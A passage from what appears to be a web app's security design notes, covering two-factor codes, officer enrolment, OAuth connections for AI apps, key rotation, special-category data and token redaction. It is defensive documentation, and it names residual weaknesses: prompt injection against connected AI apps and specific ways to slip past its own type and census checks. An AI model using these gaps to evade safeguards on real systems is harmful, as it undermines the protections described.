step either side, so allowing for a phone clock that is slightly out. Emailed
codes and recovery codes were already single-use; an authenticator code could
be accepted again within that time. Now it is accepted once, as RFC 6238
section 5.2 recommends (`INV-AUTH-014`).

**What a member sees.** Nothing, normally. A member who signs in, or confirms
it is them, twice inside the same half-minute is told the code did not match
the second time, and enters the next code their app shows. The refusal is the
same answer as a wrong code and counts toward the same two-factor lockout (five
failures, then fifteen minutes). At sign-in, the failure that locks the account,
a code or a passkey, is now answered with the lockout message straight away, as
confirming it is you already was; the two enrolment pages still answer that
failure as a wrong code, and show the lockout on the next try.

**Refused while locked out.** A correct authenticator code, emailed code or
recovery code is refused while a lock is in force, by the claim itself, so a
lock another request wrote after this request's own check is honoured too. A
passkey is not given that condition: its assertion is a signature, not a code
that can be guessed, and it is still refused by the lockout check every passkey
sign-in starts with.

**What is stored.** `Member.totpLastAcceptedStep`, the time step of the last
code accepted: a whole number, not a secret, and never logged with a code. A
correct code is accepted by one guarded update that records its step only while
the stored step is lower and the member is not locked out; a code for that
step or an earlier one is refused, and so is a correct code while the account
is locked out, even when the lock was written after the request checked for
one. Enrolment saves the step of the code that enrolled the app, so that code
cannot then be used to sign in; enrolling the same app again never moves its
step backwards. Clearing the app (an officer reset, an account
erasure, retention anonymisation, or a switch to emailed codes) clears the
step with it.

**Stated limits.**

- **Single use is complete once the previous release has drained.** During a
  blue/green switch the old colour neither reads nor records the step, so a
  code it accepts is not recorded, and it can accept a code the new colour has
  already used. The migration only adds the column.
- **A code one step ahead uses up the current step too.** If a phone runs
  slightly fast and its next code is accepted, every code up to that step is
  then refused, so the member's next attempt may wait for one more code.
- **A data-key re-wrap at the same instant refuses one attempt.** The claim is
  guarded on the stored secret it read, as recovery codes are on their hash, so
  a secret re-written under a new key between the read and the claim refuses
  that code, and the refusal counts as a failed attempt. No step was recorded,
  so the same code works if the member tries it again.
- **Only a code used in the same instant reaches the update.** A wrong code,
  and a code whose step was already used, are both refused while the code is
  matched, before anything is written. Only a code another request used
  between this request's read and its update is refused by the update itself,
  one database step later. The difference in time says only that the code's
  step is already spent, which makes the code useless.
- **An emailed or recovery code sees a lock as committed when its claim
  runs.** Those claims read the member's lock inside their own update, so a
  lock committed before then is honoured; a lock still being written at that
  same instant is not waited for. The authenticator claim updates the member
  row itself, so it does wait, and re-checks.
- **The failed-attempt counter is reset only beside a lock.** When failures
  reach the ceiling at the same moment as a successful sign-in, the success
  wins and no lock is set; failures counted after it count afresh. Failures
  recorded while a lock is in force still count, and reaching the ceiling
  again moves the lock to fifteen minutes from that failure, never earlier.

## Officer two-factor (#4618)

Audience: Operator, Developer.

**The threat.** An officer who can move money or change security settings
signs in with a password, or a password and an emailed code. A phished
password plus a compromised mailbox is the whole account.

**The rule (`INV-AUTH-012`).** Full Admins, and officers whose role can edit
Finance or Support & System, must hold an authenticator app or a passkey. A
role editor's **Two-factor** choice can add a role (**Required**) or drop it
(**Not required**); Full Admin stays required whatever a role says. The rule
is on (#4620). Rolling back `OFFICER_SIGN_IN_ENFORCED` hides the card and the
report and makes the policy route answer 404; the lost-factor reset below
stays open wherever the club-wide module is on.

**Grace.** The first refresh that finds an officer required without an app or
passkey stamps `twoFactorGraceStartedAt` once, with the database clock. Grace
is a club setting, 0 to 60 days (14 by default), counted in club days. After
it, the officer reaches only the enrolment pages, the profile security card,
"Confirm it's you" and sign-out. An officer who is also being made to change their password can
still do that, because enrolment waits for it; the signed-in pages hold back
the "confirm your details" wizard until they have enrolled, because it would
cover the passkey card and could not be saved. A required officer cannot
delete their last passkey; the check runs under their member row lock.

**Lost factor.** The reset is open whenever the club-wide two-factor module
is on or officer sign-in is switched on (`factorResetAvailable`, owner
decision 30 Nov 2026, #4620); with both off the button is absent, the route
answers 404 and the command writes nothing. The module alone makes every
member enrol, and a member cannot add a factor while a sign-in still owes
one, so a member who holds only a passkey and loses it is restored this way.
Another Full Admin opens the member and resets it after
confirming it is them (step-up, `INV-AUTH-010`, asked for here even after a
rollback). They cannot reset
themselves. One transaction clears the authenticator, recovery and emailed
codes and every passkey, ends the member's sessions and stamps
`factorsResetAt`; the audit row names the admin. The member is emailed after
commit. Resetting a required officer never starts a new grace period (the
reset writes a missing grace stamp with its own time); a member reset before
the rule reached them still gets their first grace period, and that is
everyone reset before the switch-on or after a rollback. An enrolment from a
session older than the reset is refused with 409. A club whose only Full
Admin lost their factor runs, on the server,
`pnpm run auth:reset-factors -- --member <email>`, under the same rule; its
audit row names the `officer-factor-reset` system actor.

**Sign-in (ALP-810).** A required officer who has an app or a passkey is
asked for it at every sign-in (password, emailed link or Google), whether or
not the club-wide module is on. The session carries `officerSignInChallenge`,
and every check of "is a second step owed" reads `signInChallengeOwed`, the
module or that claim. The challenge takes an app code, a passkey or a
recovery code; an emailed code is refused with 403 and not counted as a
wrong attempt, and the verify page does not offer it. A recovery code
finishes the challenge but never counts as a fresh proof (`INV-AUTH-008`).
While it is open, no emailed code is sent to that session
(`officerSignInChallengePending`).
An officer with only an emailed code is not challenged while the module is
off: they see the grace reminder, then the enrolment gate. At the switch-on
deploy an officer's open session is sent to verify on its next request, even
one that passed the club-wide module's challenge with an emailed code: a
refresh keeps an earlier pass for a required officer only when it used an app
(or the code that set one up), a passkey or a recovery code
(`passedChallengeStillStands`, #4620). An
AI app connection they approved earlier is refused until they approve it
again after passing the challenge (`INV-MCP-005`).

**Adding a factor waits for the sign-in challenge (ALP-810).** For every
member, officer or not: while a sign-in challenge is owed and not passed, a
member who already holds a factor (a passkey included) is refused with 403 by
the routes that send or enrol an emailed code or set up or enrol an
authenticator app. The rule is `enrolmentWaitsForSignInChallenge`, asked
through `signInChallengeEnrolmentBlock`. A member with nothing enrolled still
enrols, which is how they get a factor. Passkey registration already waited
for the challenge.

**Stated limits.** The report lists who is required and not yet enrolled; it
is a Full Admin view only. An emailed code still signs a member in where the
club-wide module allows it; it just does not meet this rule. A required
officer with an emailed code and a passkey, at a club with the module on, can
no longer finish sign-in with the emailed code.

## Admin role preview (#4812)

A Full Admin can preview admin as one access role. The preview is view only
and follows `ADMIN_PREVIEW_LIVE`, on since admin hubs went live (C18, #4815).

### The cookie

- Name `admin-preview-role`. HttpOnly, SameSite=Strict, Path=/, Secure in
  production, Max-Age two hours.
- Value `<start ms>.<role token>.<signature>`. The signature is an HMAC-SHA256
  with the Auth.js secret over the member who started the preview, the start
  time and the role. A cookie signed for another member, or with any part
  changed, is ignored. So is one that is in the future or at least two hours
  old, whatever the browser kept.
- Honoured only for a member who is a Full Admin on a fresh read of their
  roles, for a current role other than Full Admin with at least one admin
  area. The role's levels are intersected with the member's own.
- Cleared on Exit, when another role is chosen (the old one is audited as
  stopped first), on a sign-out that actually deletes the session cookie, and
  on a sign-in callback that issues a new session cookie.
- `ADMIN_PREVIEW_STARTED` and `ADMIN_PREVIEW_STOPPED` audit rows are written
  before the cookie changes.

### What it cannot do

- Write. `requireAdmin` and the finance API guard refuse every write before the
  handler. Member, booking, payment, group, induction and lodge kiosk writes
  that decide standing themselves call `refuseWhilePreviewing`, or go through
  `checkLodgeAuth`, which refuses them. A census fails on a handler that names
  a standing helper without one.
- Widen the member. The preview's matrix is never above the member's.
- Reach AI app (MCP) connections, which never read the cookie.

### Accepted limits

- Screens decide what to show from the previewed role; the routes still decide
  what is allowed. A screen that reads roles another way than the two censuses
  look for could show a control, and its route still refuses the write.

## AI app connections (ALP-653)

Audience: Operator, Developer.

**The threat.** A member can hand an AI app (an MCP client) the power to act
as them on the club's live site. A stolen app credential, an app that is not
what it says, or an app steered by text it reads could then read or change
that member's club data, and whatever the app reads goes to its provider. The
rules are `INV-MCP-001` … `INV-MCP-009`
([`mcp-connections.md`](invariants/mcp-connections.md)); the operator view is
[the guide](guides/mcp-server.md).

**The controls.**

- **Off by default.** The `mcpServer` module is the only switch; while it is
  off every connection route, the approval screen and the discovery documents
  answer 404, each handler checking the flag itself (`INV-MCP-001`).
- **The club decides who may connect, and how far** (`McpSettings`): members on,
  officers off, view only and three approved app hosts by default. The policy
  is checked at approval and on every request, so changing it reaches existing
  connections at once (`INV-MCP-002`). Saving it needs `support` edit and is on
  the fresh-proof list (`INV-AUTH-010`).
- **Approval only on the website, by a signed-in member.** Kiosk accounts and
  unverified emails are refused; a forced password change or owed two-factor
  step comes first. A connection can never approve, list or end connections,
  or read or save the policy: those routes refuse the internal principal header
  with 403.
- **Bounded OAuth bodies:** registration JSON and token/revocation forms are
  limited to 64 KiB before parsing, including requests without Content-Length.
- **OAuth 2.1, public clients only** (`INV-MCP-003`): authorisation code with
  PKCE S256; redirects only to an exact approved host or to loopback, checked at
  registration and again at approval; five-minute single-use codes; one-hour
  access tokens; single-use rotating refresh tokens; every code and token stored
  as a SHA-256 hash ([`TOKEN_HASHING.md`](TOKEN_HASHING.md)) and bound to this
  site's `/api/mcp`. Reusing a code or refresh token ends the connection.
- **The connection is the member's sign-in, not a new identity**
  (`INV-MCP-005`). `auth()` accepts a 30-second HMAC-signed `x-mcp-principal`
  header (key derived from `AUTH_SECRET` with its own label) and builds the
  session through the same `session-refresh.ts` code as a browser, from the
  approving sign-in's time and two-factor result. The maximum session age,
  password changes, disabled logins and role changes therefore end or narrow
  a connection by the same code. A header that does not verify reads as
  signed out and never falls back to a cookie. A value is honoured only while
  the loopback call it was issued for is in flight in the issuing process, and
  log redaction blanks the header, so a copied value cannot be replayed. `lastAuthenticatedAt` is never
  set.
- **Every action meets the route's own guards** (`INV-MCP-007`): it is sent to
  the site over loopback, never by calling a handler. Fresh-proof, sign-in,
  provider, scheduler, kiosk and browser-only routes are permanent exclusions,
  refused before dispatch even if catalogued, and every API route method must
  be an action or have a permanent reason or a census test fails
  (`INV-MCP-006`). No route is deferred to a later stage (ALP-727).
- **Officer actions only within the officer's role and approval**
  (`INV-MCP-009`). An officer action is offered and run only for someone
  holding its admin area at the level its route's guard demands, on a
  connection approved on the officer screen; the route still decides with
  the officer's real permissions. `mcp-composed-surface.test.ts` walks every
  catalogued action at once for member and officer reach, view only and the
  website-only answers.
- **Rate limits.** `mcpClientRegister` 20 an hour per address;
  `mcpToken` 60 per 10 minutes per address (token and revoke);
  `mcpUnauthenticated` 60 a minute per address for a request without a valid
  token; `mcpCall` 120 a minute per connection; `mcpApprove` 20 an hour per
  member. Calls are limited per connection, not per address, because every
  member of one AI provider arrives from that provider's addresses. For the
  same reason the route limiters an action reaches (`applyRateLimit` and the
  address backstop of `applyMemberScopedRateLimit`) key a loopback call by
  `mcp:<connection id>` once its principal header verifies
  (`rateLimitSubject`); an unverified header is counted by address.
- **Audit** (`INV-MCP-008`, category `security`): approvals, member and
  officer disconnects, policy saves, and every call of a change action, never
  its arguments or result.

**Stated limits.**

- **Prompt injection is not preventable here.** Text members type into
  bookings, notices and profiles can try to steer the app. Mitigations: view
  only by default, destructive actions marked for the app, payments and sign-in
  out of reach, a draft booking that holds no beds, server instructions telling
  the app that such text is information, and an audit row for every change.
- **Officers' connections.** A member action answers an officer's
  connection as it would that person as a member: routes with an officer
  branch drop officer reach for a connection (`INV-MCP-006`). Officer
  actions, in all seven admin areas, send other members' data to the
  officer's AI provider, so `officersMayConnect` is a separate switch, off by
  default; a club should cover it in its privacy notice first. An officer
  action runs only on a connection the officer approved on the screen that
  says the app can act as an officer (`McpGrant.officerConsentAt`,
  `INV-MCP-009`); an earlier approval keeps its member actions only.
- **Not audited:** read-only action calls, and connections ended by the app or
  the system (app revocation, reuse, replacement, the approving sign-in
  ending, an approval never collected). `McpGrant.endedReason` and
  `lastUsedAt` are the record.
- **The policy save asks for a fresh proof on the website.** It is a listed
  route (`INV-AUTH-010`). Connections cannot reach fresh-proof routes at all,
  because those are permanent exclusions.
- **Loopback is assumed.** Actions go to `127.0.0.1:$PORT`; a server not
  listening on loopback answers no action.
- **No scheduled job sweeps MCP codes or tokens.** A connection's expired
  tokens are deleted at its next token issue, and its codes and remaining
  tokens when it ends; until then they stay as hashed rows that can no longer
  be used.

## Data-encryption key ring (#4456)

Audience: Operator, Developer.

**The threat.** `AUTH_SECRET` signs every session. Before #4456 it was also the
root of every key protecting data at rest — the integration credentials (Xero,
Stripe, Google, backup, AI and Alpine Central Server keys, the Xero token set),
members' authenticator-app secrets and the two-factor code hashes. One leaked
value therefore let someone forge an admin session **and** decrypt every
stored credential from a backup, and the secret could not be rotated after a
leak without destroying all of that data.

**The design.** `DATA_ENCRYPTION_KEYS` holds a ring of 32-byte keys, one module
(`src/lib/data-encryption-keys.ts`) is the only source of them, and sessions
keep `AUTH_SECRET`. The operator view is in
[`CONFIGURATION.md`](../CONFIGURATION.md#data-encryption-keys-4456); the rules
the code holds to are:

- **A write uses the current (first) key**, recorded on the row: a
  credential's `secretSource` becomes `DATA_ENCRYPTION_KEY:<id>` (label
  `integration-credential:v2`), an authenticator secret is `v2:<id>:…`, a code
  hash is `<id>:<hex>`. No schema change; nothing old is rewritten.
- **A read uses the key its row names and no other.** Keys are never tried in
  turn, so there is one deterministic answer, and a row naming a key the
  deployment no longer holds is the existing "needs re-entry" state, not a
  guess or a crash.
- **Each use has its own HKDF-SHA256 sub-key** of a ring key (credentials,
  authenticator secrets, code hashes), so no two uses share key material.
- **With no ring set, nothing stored changes**: the auth secret is the current
  key and every format is byte-for-byte what it was. That is what makes the
  release safe to deploy blue/green. Only the setup step differs: red while a
  credential or an authenticator secret is stored under the auth secret alone,
  so `setup:check` exits 1 until a key is set.
- **A bad ring fails closed.** Any malformed, short, single-byte, duplicate-id
  or duplicate entry makes the whole ring invalid, and so does a key that is
  the auth secret (its text, or its bytes as base64, hex or UTF-8) or one whose
  bytes are all printable ASCII (a password). Readiness (`/api/health/ready`)
  fails, capture refuses, ring rows report "cannot be read", rows still on the
  auth secret stay readable, and setup readiness goes red naming the entry —
  never its value.
- **No write falls back to the auth secret over ring data.** While no ring is
  set but a credential, authenticator secret or recovery code names a ring key,
  credential capture, the Xero refresh, two-factor enrolment and recovery-code
  replacement refuse (`data-encryption-legacy-write-guard.ts`), so a lost ring
  never quietly puts new secrets back under the auth secret. The setup step's
  "ring missing" verdict reads the same predicate. Email codes and sign-in
  challenges live minutes and leave nothing behind, so they are still issued.
- **No key material is logged.** Errors and readiness name an id or a position
  only, a key object prints as its id, and a spread copy of it carries no
  material.

**Recovery codes at cut-over.** A keyed hash cannot be re-keyed, so recovery
codes issued under the auth secret stop working the moment a ring is set. The
owner chose this over keeping the auth secret in the ring for them (decision
of 1 Nov 2026 on #4456): it lets the auth secret leave the data path entirely.
A member still holding such codes is told on the sign-in challenge and on their
profile to generate a new set. Under the ring they are only refused, so an
instance started without it would accept them;
`pnpm run data-keys:reencrypt --expect-fingerprint <fingerprint from Admin → Club settings → Setup> --retire-legacy-recovery-codes` rewrites each one
so that no release accepts it, and keeps it unused so the notice still shows
([`TOKEN_HASHING.md`](TOKEN_HASHING.md#keyed-code-hashes-and-the-data-encryption-key-ring-4456)).

**Moving rows off the auth secret.** `pnpm run data-keys:reencrypt` re-encrypts
every credential and authenticator secret not under the ring's current key,
one row per short transaction, through the writers that already own each row:
the credential store's compare-and-set (audited as the named
`data-key-reencrypt` job, `INV-PRIV-020`), and a claim on the exact stored
value for an authenticator secret (audited as
`security.two_factor.secret_rewrapped`). A concurrent writer wins and the row is
retried. The Xero token set is moved only while no refresh holds its lease, so
a refresh that has spent its token at Xero always saves the new one
([`CONCURRENCY_AND_LOCKING.md`](CONCURRENCY_AND_LOCKING.md#the-data-key-re-encrypt-joins-the-row-claims-and-takes-no-advisory-key-4456)).
It prints counts and key ids only: an unexpected error is reported by its class
and code, because a database error's message can echo the row it failed on.
Because its ring comes from its own environment (and `.env` fills anything not
exported), a run that writes needs `--expect-fingerprint`, copied from the Data Encryption Key card in Admin →
Club settings → Setup, and refuses unless
its own target key has it; this also stops a stale ring whose first key is an
older one from moving rows back. Only the running app's page shows that
fingerprint: `setup:check` reads the same shell environment as the command, so
it calls its key "this shell's key" and prints none, and the command's own
output prints its fingerprint only as something to compare. A value that is
not fingerprint-shaped is refused without being repeated, in case a key was
pasted. As a second guard it decrypts a row already stored under the target id
and refuses if that fails. Setup stays amber while a credential or an
authenticator secret is under an older ring key, so a key is removed only once
none names it (recovery codes under it are retired with it). The fingerprint is 64 bits
of SHA-256 over a fixed domain label and the key, used for nothing else, so it
says nothing usable about a 256-bit key and is never a sub-key or a hash the
app stores.

**Retiring the legacy key.** Until `DATA_ENCRYPTION_LEGACY_KEY=retired` is set,
a row naming the auth secret is still READ under it, so someone holding a leaked
auth secret and write access to the database could plant a credential or an
authenticator secret the app would accept. Once the re-encrypt reports nothing
left, the switch refuses those reads: the auth secret then signs sessions and
links and nothing else. It is a read switch only; the ring already decides every
write. Set without a ring, or to any other value, it fails readiness and refuses
writes rather than letting the auth secret back in
([`DEPLOYMENT.md` → Retiring the legacy key](../DEPLOYMENT.md#retiring-the-legacy-key-4456)).

**Stated limits.**

- Rows written before the ring stay readable under `AUTH_SECRET` until the
  re-encrypt moves them and the legacy-read switch is set; until then the
  current auth secret reads them. Both are operator steps, so a club that sets
  a ring and stops there keeps that coupling for its old rows.
- The re-encrypt retries a row that lost its claim a bounded number of times
  (three passes, two seconds apart), then reports it and exits 2; running it
  again moves it.
- An older release cannot read ring rows, so the variable must not be set until
  the previous release has drained (the runbook's first step).
- The keys live in the environment of each app container, like `AUTH_SECRET`;
  a host compromise exposes them. A cloud KMS was rejected as the default
  because clubs self-host on one server; the ring leaves room for one later.
- Authenticator secrets carry no row binding (no GCM associated data), as
  before; credentials keep theirs (`provider:key:label`).

## Dietary/allergy information (special-category data)

Audience: Developer, Agent, Operator.

`Member.dietaryRequirements` (#2941) and each stay's
`BookingGuest.dietaryRequirements` (#3029) hold health-related personal
information, children's included. The rule is `INV-PRIV-022` in
[`invariants/analytics-and-privacy.md`](invariants/analytics-and-privacy.md#inv-priv-022);
this section records how it is enforced.

- **Absent by default, not filtered.** Every application Prisma client omits the
  column (`src/lib/prisma-global-omit.ts`), so a Member read that does not ask
  for it does not carry it — including nested includes and the row an update
  returns. `src/lib/member-dietary.ts` is the only module that asks, and only for
  a caller holding a grant: the member themself (the grant takes their session),
  their own data export, an admin whose OWN database row and access roles reach
  **membership** (the grant re-reads them and ignores any session matrix), or a
  merge whose Full Admin the grant re-checks in the database, scoped to the two
  members being merged. A booking value is read by an admin whose own rows reach
  **bookings** (view; edit to change one row through
  `PATCH /api/admin/bookings/[id]/guest-dietary`), by the kiosk's `admin` and
  `hut-leader` tiers for that day's present guests only, and by the subject's
  own export for their own guest rows. A booking grant cannot read a profile,
  nor a profile grant a booking. A grant is an opaque object whose authority
  lives in a module-private map, so a copy of one is not a grant.
- **The booking write side hands out tokens, not values — and its real fence is
  its importer list.** Its half of the boundary,
  `src/lib/member-dietary-booking-writes.ts`, is the only other file that may
  name the column; it mints no grant, and its carries are scoped to their
  source booking. Its two fragment builders necessarily return the plain value
  for Prisma to write, so what holds is the census: a closed list of booking
  writers may import it, none may name a grant or reader, the builders may
  appear only as a `...` spread operand, nothing imported from it may be
  renamed, and seeding may only come from the toggle. Its carries are scoped to
  their source booking, which stops an accidental cross-booking capture, not a
  deliberate one. That is a text scan and holds no stronger than one; the
  importer list plus review is the fence. Every guest create
  site takes a required dietary decision from it, and the held-party
  planners carry a value only by unique identity, never by position
  (`INV-MOD-059`); a writer never holds the value in readable form.
- **The type does not say so.** `src/lib/prisma.ts` keeps the plain
  `PrismaClient` type, so the compiler still shows the field on every row; a read
  outside the module gets `undefined`, never the value.
  `member-dietary-access-census.test.ts` is a TEXT scan of `src/`, `scripts/`,
  `prisma/` and `e2e/`. It fails on any other select, local omit override,
  raw-SQL read of the column, whole-row raw read or omit-less client; it confines
  the field's spelling (in `src/`), imports of the module, and calls of the merge
  engine (which mints a scoped grant internally) to listed files, none on an
  egress path (a booking-value entry may be allowed, by name, onto the booking
  or kiosk family only), and refuses a re-export, exported alias or minting
  wrapper of a grant or reader, a booking writer that names a grant or reader,
  and any writer but the module naming the column. It does
  NOT trace data flow: a listed file reading the field off an ordinary row, or
  passing a value it legitimately holds onward, stays green. Review covers that.
- **Redaction as a backstop.** The log/Sentry redactor strips `dietary`/`allerg`
  keys, and the audit sanitizer redacts any string or structure under such a key
  while keeping the booleans that record which field changed.
- **The AI diagnostics role cannot read it.** Its Member and BookingGuest
  grants are column allowlists (`provision-role.ts`) that include neither
  column.
- **A stay's value is cleared after the stay** (`INV-PRIV-023`): a nightly job
  nulls `BookingGuest.dietaryRequirements` a club-set number of days (default
  30, ships on) after the stay's `stayEnd`, for every guest and booking status,
  through `clearExpiredStayDietaryValues` in the write half. It audits a count
  only and takes no advisory lock. The profile value is current and is not
  cleared by it; turning the field off does not clear anything.
- **Backups contain it**, like every other column; see
  [`guides/backups.md`](guides/backups.md). Backups taken before the after-stay
  clear still hold a cleared value until they age out.

## Caller IP address (#5399)

Audience: Operator, Developer.

For a visitor's request, the per-address rate limits, the lodge PIN lockout and
the audit log all take the caller's IP from one helper, `getClientIp()` in
`src/lib/rate-limit-http.ts`: the last `X-Forwarded-For` address, or
`X-Real-IP` when that header is absent, else `unknown`. The first address is
whatever the caller sent, so a route that read it would let an audit row show an
address the caller chose behind a proxy that appends to the header. A lint arm
refuses a read of a client-address header anywhere else, platform headers such
as `CF-Connecting-IP` included.

The address is the one the hop nearest the app saw. It is the visitor's only
where [`DEPLOYMENT.md`](../DEPLOYMENT.md#public-rate-limits-and-proxy-headers)'s
conditions hold: behind more than one proxy the nearest hop must resolve and
overwrite the header, and with no proxy the caller sets both headers freely.
Not every audit row holds a visitor's address in that column: a scheduled job
can record its own tag there, and a row written without a request has none.

## The site's own address in links (GHSA-q9f4-243m-6f54)

Audience: Operator, Developer.

The site's own origin comes from configuration, `NEXTAUTH_URL`, and server code
reads it through one of two helpers (`INV-SSOT-012`): `getAppBaseUrl()` in
`src/lib/app-url.ts`, or `configuredAppOrigin()` in `src/config/app-origin.ts`
where an unset setting must give no address. Neither takes an argument. The address a request claims (`Host`, `X-Forwarded-Host`,
`request.nextUrl`, which Next.js derives from them, and `request.url`) is
whatever the caller sent wherever a proxy does not overwrite it, so no link,
redirect or stored address is based on it. With no `NEXTAUTH_URL` set the
origin is the built-in `http://localhost:3000`.

Where a member tells the app which page they were on (the issue-report widget
posts the browser's address), `rebaseOntoAppOrigin()` keeps the path, query and
fragment and places them on the configured origin. The host that was sent is
discarded. `src/lib/issue-report-page-url.ts` applies it when a report is
stored and again when the admin list and detail read one, so a row written
before this rule is held to it as well.

`src/lib/__tests__/request-origin-census.test.ts` fails on a new read of the
request's host, or of the request's address as a base address, outside the two
expressions it lists with their reasons. Both send the value back only to the
caller who supplied it: the Content-Security-Policy for the display pages adds
the request's own origin, and the sign-in rate-limit answer carries a login
address built from the request's own URL. The census matches text and names in
its header what it cannot see.

### Single-use links in email (`INV-AUTH-015`)

An email that carries a single-use or bearer link (sign-in, password reset,
email verification, invitations, nominations, membership cancellation, pay,
quote, group and school confirmation, chores, the booking calendar file) gets
that link from `buildTokenLink()` in `src/lib/email-token-links.ts`, on
`getAppBaseUrl()`. The raw token is never template data: a template places one
whole value such as `{{resetUrl}}`. For these emails:

- the saved Public URL is not applied, and `{{BASE_URL}}` is the configured
  origin, so every address in them stays on `NEXTAUTH_URL`;
- the editor refuses `{{token}}`, and refuses a link value with any text against
  it; it must stand alone, with a space or line break on each side;
- the send path sets aside a saved template whose link is not on its own, is
  missing, or uses `{{token}}`, and sends the built-in wording instead. The
  editor marks such a template as not being sent;
- a body saved in the old default form (`{{BASE_URL}}/reset-password?token={{token}}`)
  is read as its link value, keeping the rest of the officer's wording.

`TOKEN_LINK_TEMPLATES` is the one list of these emails.
`sendEmail`'s `templateData` accepts a `TokenLink` only for a
`TOKEN_LINK_TEMPLATES` email, under that row's `link` key, and only when the
link was built for that row's `route`: `TokenLink<R>` carries the route
`buildTokenLink` was given. A link built for another route, a link whose route
is a union or is picked at run time, and a name union whose rows name different
routes are refused. The admin-alert wrappers (`sendToAdmins`,
`sendAdminAlertTo`, `sendUnmuteableAdminAlert`) refuse a link in their data,
their `build` result and their recipients.
`src/lib/__tests__/token-email-sender-census.test.ts` fails when another file
joins a token-link path to an origin, when a sender of one of these emails does
not build its link with `buildTokenLink`, or when any template may use
`{{token}}`, or when production code under `src/` reaches one of those four
senders other than by a direct call, declares a type parameter whose
constraint names `TokenLink` outside a plain data bag, or renames `TokenLink`
on import or re-export. The census still cannot see a path held in a variable and
joined later, a path joined without a leading slash, or a `templateName`
passed through a helper other than `sendEmail`.

What this does not cover:

- An email already queued for retry when this rule was deployed is resent as it
  was stored.
- Pages in the browser build share links from the address the browser is on.
- A member's own words in an alert (a page title, a description) are shown as
  escaped text. The app makes none of it a link, but a mail client may turn an
  address a member typed into one.
- The type check reads `templateData`, and refuses a `TokenLink` in `subject`,
  `text`, `to`, `logRecipient` and the wrappers' `emails`. `html` is a plain
  string, and a template literal that holds the link widens to `string`. A
  sender or template function that takes a plain `string` can also carry a
  link the brand no longer sees. A sender that takes a link as a parameter
  must type its route (`TokenLink<"chores">`). Even then, a value merged from
  two links (`Object.assign({ x: chores }, { x: login }).x`, or any helper
  returning `A & B`) passes either route's parameter type, since `A & B` is
  assignable to `A`; passed to `sendEmail` directly, it is refused.
- A link held in a generic type parameter (`<L extends TokenLink<"magic-login">>`)
  is not checked by the type: the route check cannot resolve `L` inside the
  function, under any template or key. The census refuses, in production code
  under `src/`, a type parameter whose constraint names `TokenLink` anywhere
  (`TokenLink & {}`, a union, parentheses, a nested type argument), unless the
  whole constraint is one object type: a generic data bag
  (`<T extends { resetUrl: TokenLink<"magic-login"> }>`) is refused by the type
  itself. The census parses TypeScript, so it catches `links.TokenLink` and
  conditional constraints. It does not resolve names: a constraint that
  reaches `TokenLink` only through another name passes it and the type check.
  That covers a local type alias, an interface or bag property
  (`L extends Holder["link"]`, `L extends T["link"]`), `typeof` a value
  (`L extends typeof sampleLink`) and `ReturnType<...>`. An import or
  re-export that gives `TokenLink` another name (`TokenLink as Link`, or
  `import Link = links.TokenLink`) is refused.
- A property typed `any` is refused; a whole `templateData` bag or `build`
  result typed `any`, or cast, is not checked.
- A `TokenLink` widened to `string`, or stored in a wider type first, is
  invisible to the brand. That includes `const wide: EmailTemplateData = { resetUrl }`,
  `{ link: flag ? resetUrl : fallbackString }`, and a template literal holding
  the link. Two senders widen a link today, each for its own route:
  `bookingIcsDownloadUrl` returns a `string`, composed into `{{ical}}`, and
  the chores sender composes `choreLinkNote` from its link. Neither value is
  checked by route.
- Explicit type arguments (directly or on an alias), `.call` and `.apply` skip
  the type check; `.bind`, an alias, the function passed as a value or a sender
  read by a string key can, depending on how it is typed. The census refuses
  all of these in production code under `src/` (tests are not scanned); the
  types do not. A string key is refused when it is the sender's whole name as a
  string; a key assembled at run time is not seen.
- The census reads tracked files (`git ls-files src`), so a new file is seen
  once it is added to git; CI always sees committed files. `scripts/` and
  `e2e/` are not scanned; neither calls a sender today
  (`e2e/helpers/mailpit.ts` names `sendEmail` only in a comment).

Before this rule, the issue-report route accepted an origin taken from
`X-Forwarded-Host` or `Host`; three other places fell back to the request's
origin, and five redirects to the request's URL, when `NEXTAUTH_URL` was unset.
In a deployment where a caller could set those headers, a signed-in member
could make the link in the officers' issue-report alert, and the page link in
the admin issue-report page, point at another site. The reference deployment
was not affected: its Caddy sets the forwarded headers itself.

## Token-bearing URL paths

### Context

Some emailed confirmation and payment links carry 256-bit tokens in URL paths:

```
https://<host>/membership-cancellation/<token>
https://<host>/chores/<token>
https://<host>/nominations/<token>
https://<host>/pay/<token>
https://<host>/booking-requests/verify/<token>
```

`TOKEN_PATH_PREFIXES` in `src/lib/token-bearing-url.ts` is the full list.

URL paths are routinely captured by:

- Next.js / Node access logs
- Reverse-proxy logs (Caddy, in our deployment topology)
- Sentry and any other observability tooling that captures request
  metadata
- Browser history
- The `Referer` header of any outbound link click from the confirmation
  page

### Residual risk

Some token routes are also session-bound; others are intentionally public
opaque-token flows. A stolen public payment, chore, nomination, or booking
request verification token can act as the bearer credential for that specific
workflow until it is used, revoked, or expires.

### Mitigation

The shared text redaction layer (`src/lib/redact-sensitive-json.ts`)
strips the token segment from any supported token-bearing path before the
value is emitted by the Pino logger or attached to an `err` payload. This
covers structured request logs, captured error stacks, URL-encoded login
callback paths, and any other observability surface that flows through
`redactSensitiveText`.

Caddy's log filter (`deploy/caddy/log-redaction.caddy`) cannot import that list,
so it repeats it. `src/lib/__tests__/token-path-redaction.test.ts` reads every
`[token]` page and API route from `src/app` and fails when either one misses a
route, plain or URL-encoded, once or twice. It also fails on a dynamic segment
name it has not been told is a secret or not, so a token under another name is
noticed. A group booking's join code (`/join/<code>`) is deliberately not
redacted: it is short, reusable and made to be shared, and its public lookup
returns only summary fields.

A credential in the query is redacted the same way: an OAuth `code` or `state`,
an access or refresh token, a Stripe client secret, an emailed link's `token` and
a display preview's grant. `TOKEN_QUERY_KEYS` (`src/lib/token-bearing-url.ts`) is
the application's one list. Caddy repeats it, and the same test fails when either
side has a key the other lacks. Nothing on disk says which query parameter is a
credential, so a new one is added to both by hand. Inside a login address, where
the query is URL-encoded, everything after the credential is redacted too. Sentry
also records a query on its own, without the `?`, and that is read as a query too.

The value of a `Basic` or `Bearer` authorisation is hidden wherever its
`Authorization` name stands in front, in quotes or not. A line break written as `\n`
ends it, in quotes or not, and a quoted phrase holding one loses only its first word.
Without that name, a word after "Basic" goes only when it decodes to a user name and
password, so "Basic membership" stays readable. A quoted value after "Bearer", or the
first word of one, goes only when it holds the characters of a token, with a digit or a
capital inside it. `Bearer "invalid_token"` stays, and so does a token made only of
plain words, which cannot be told from it. A quoted phrase after either word is read
again for another authorisation inside it.

A name that holds a credential hides the value after it, in a sentence
